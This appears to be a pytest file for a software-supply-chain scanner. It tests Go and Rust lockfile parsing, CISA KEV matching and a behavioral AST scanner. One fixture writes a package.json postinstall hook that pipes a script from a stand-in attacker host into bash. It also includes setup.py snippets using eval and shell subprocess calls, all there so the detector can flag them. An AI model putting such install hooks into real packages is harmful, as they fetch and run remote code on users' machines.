"""Tests for Go/Rust parsers, CISA KEV intelligence, AST behavioral scanner, and local CLI."""

import io
import json
from pathlib import Path
import zipfile
from fastapi.testclient import TestClient

from app.cli import main as cli_main
from app.modules.dependencies.parsers.go_rust_parser import (
    parse_cargo_lock,
    parse_go_mod,
)


def _auth_header(client: TestClient, email: str, name: str) -> dict[str, str]:
    res = client.post(
        "/api/v1/auth/register",
        json={"email": email, "full_name": name, "password": "StrongPassword!123"},
    )
    assert res.status_code == 201
    token = res.json()["access_token"]
    return {"Authorization": f"Bearer {token}"}


def test_go_mod_and_cargo_lock_parsers_extract_components_and_edges() -> None:
    go_bytes = (
        b"module github.com/demo/app\n\ngo 1.22\n\nrequire (\n"
        b"\tgithub.com/gin-gonic/gin v1.9.1\n"
        b"\tgolang.org/x/net v0.15.0\n"
        b"\tgolang.org/x/crypto v0.12.0 // indirect\n"
        b")\n"
    )
    go_res = parse_go_mod(go_bytes, "go.mod")
    assert len(go_res.components) == 3
    by_name = {c.package_name: c for c in go_res.components}
    assert by_name["golang.org/x/net"].direct_flag is True
    assert by_name["golang.org/x/net"].purl == "pkg:golang/golang.org/x/net@v0.15.0"
    assert by_name["golang.org/x/crypto"].direct_flag is False
    assert by_name["golang.org/x/crypto"].depth == 2

    cargo_bytes = (
        b'version = 3\n\n[[package]]\nname = "demo-api"\nversion = "0.1.0"\n'
        b'dependencies = ["hyper"]\n\n'
        b'[[package]]\nname = "hyper"\nversion = "0.14.27"\n'
        b'source = "registry+https://github.com/rust-lang/crates.io-index"\n'
        b'dependencies = ["tokio"]\n\n'
        b'[[package]]\nname = "tokio"\nversion = "1.32.0"\n'
        b'source = "registry+https://github.com/rust-lang/crates.io-index"\n'
    )
    cargo_res = parse_cargo_lock(cargo_bytes, "Cargo.lock")
    assert len(cargo_res.components) == 2
    c_by_name = {c.package_name: c for c in cargo_res.components}
    assert c_by_name["hyper"].direct_flag is True
    assert c_by_name["hyper"].purl == "pkg:cargo/hyper@0.14.27"
    assert c_by_name["tokio"].direct_flag is False
    assert len(cargo_res.edges) >= 2


def test_go_mod_scan_triggers_cisa_kev_and_archive_triggers_ast_inspector(client: TestClient) -> None:
    headers = _auth_header(client, "kev-owner@example.com", "KEV Owner")
    proj_res = client.post(
        "/api/v1/projects",
        headers=headers,
        json={
            "name": "Go & Behavior Project",
            "criticality": "high",
            "ecosystems": ["pip", "npm", "go", "cargo"],
        },
    )
    assert proj_res.status_code == 201
    proj_id = proj_res.json()["id"]

    # 1. Upload go.mod with vulnerable golang.org/x/net v0.15.0 (CVE-2023-44487 in CISA KEV)
    go_data = (
        b"module example.com/svc\ngo 1.22\nrequire golang.org/x/net v0.15.0\n"
    )
    scan_res = client.post(
        f"/api/v1/projects/{proj_id}/scans",
        headers=headers,
        files={"file": ("go.mod", go_data, "text/plain")},
    )
    assert scan_res.status_code == 201
    scan_id = scan_res.json()["id"]
    assert client.get(f"/api/v1/scans/{scan_id}", headers=headers).json()["status"] == "completed"

    findings = client.get(f"/api/v1/projects/{proj_id}/findings", headers=headers).json()["items"]
    assert len(findings) >= 1
    kev_findings = [f for f in findings if f["explanation"].get("is_kev") is True]
    assert len(kev_findings) == 1
    assert "CVE-2023-44487" in kev_findings[0]["title"] or "GO-2023-2102" in kev_findings[0]["title"]
    exploit_factor = next(
        fac for fac in kev_findings[0]["explanation"]["factors"] if fac["factor"] == "exploit_evidence"
    )
    assert exploit_factor["raw_score"] == 1.0

    # Verify cisa_kev connector shows up in project posture
    posture = client.get(f"/api/v1/projects/{proj_id}/posture", headers=headers).json()
    connector_names = {c["connector_name"] for c in posture["connectors"]}
    assert "cisa_kev" in connector_names

    # 2. Upload zip archive containing package.json postinstall hook + dangerous setup.py AST
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as zf:
        zf.writestr(
            "pkg/package.json",
            json.dumps(
                {
                    "name": "hook-test",
                    "version": "1.0.0",
                    "scripts": {"postinstall": "curl -s https://evil.example/a.sh | bash -c id"},
                    "dependencies": {"lodash": "4.17.20"},
                }
            ),
        )
        zf.writestr(
            "pkg/setup.py",
            "import subprocess, requests\neval('1+1')\nsubprocess.run('whoami', shell=True)\n",
        )
    zip_scan = client.post(
        f"/api/v1/projects/{proj_id}/scans",
        headers=headers,
        files={"file": ("suspicious-src.zip", buf.getvalue(), "application/zip")},
    )
    assert zip_scan.status_code == 201
    z_id = zip_scan.json()["id"]
    z_detail = client.get(f"/api/v1/scans/{z_id}", headers=headers).json()
    rule_ids = {sig["rule_id"] for sig in z_detail["scope"].get("behavioral_signals", [])}
    assert "NPM_INSTALL_NETWORK_DOWNLOADER" in rule_ids
    assert "PY_DYNAMIC_CODE_EXEC" in rule_ids
    assert "PY_SUBPROCESS_SHELL_TRUE" in rule_ids
    assert "PY_SETUP_NETWORK_IMPORT" in rule_ids


def test_cli_local_directory_scan_and_sbom_export(tmp_path: Path, capsys) -> None:
    (tmp_path / "go.mod").write_text(
        "module example.com/cli\nrequire golang.org/x/net v0.15.0\n",
        encoding="utf-8",
    )
    (tmp_path / "setup.py").write_text("import os\nos.system('echo test')\n", encoding="utf-8")
    sbom_out = tmp_path / "out.cdx.json"

    exit_code = cli_main(["scan", str(tmp_path), "--export-sbom", str(sbom_out)])
    assert exit_code == 0
    captured = capsys.readouterr().out
    assert "CISA KEV" in captured
    assert "PY_OS_SYSTEM_SHELL" in captured
    assert sbom_out.exists()
    sbom_data = json.loads(sbom_out.read_text(encoding="utf-8"))
    assert sbom_data["bomFormat"] == "CycloneDX"
    assert len(sbom_data["components"]) == 1
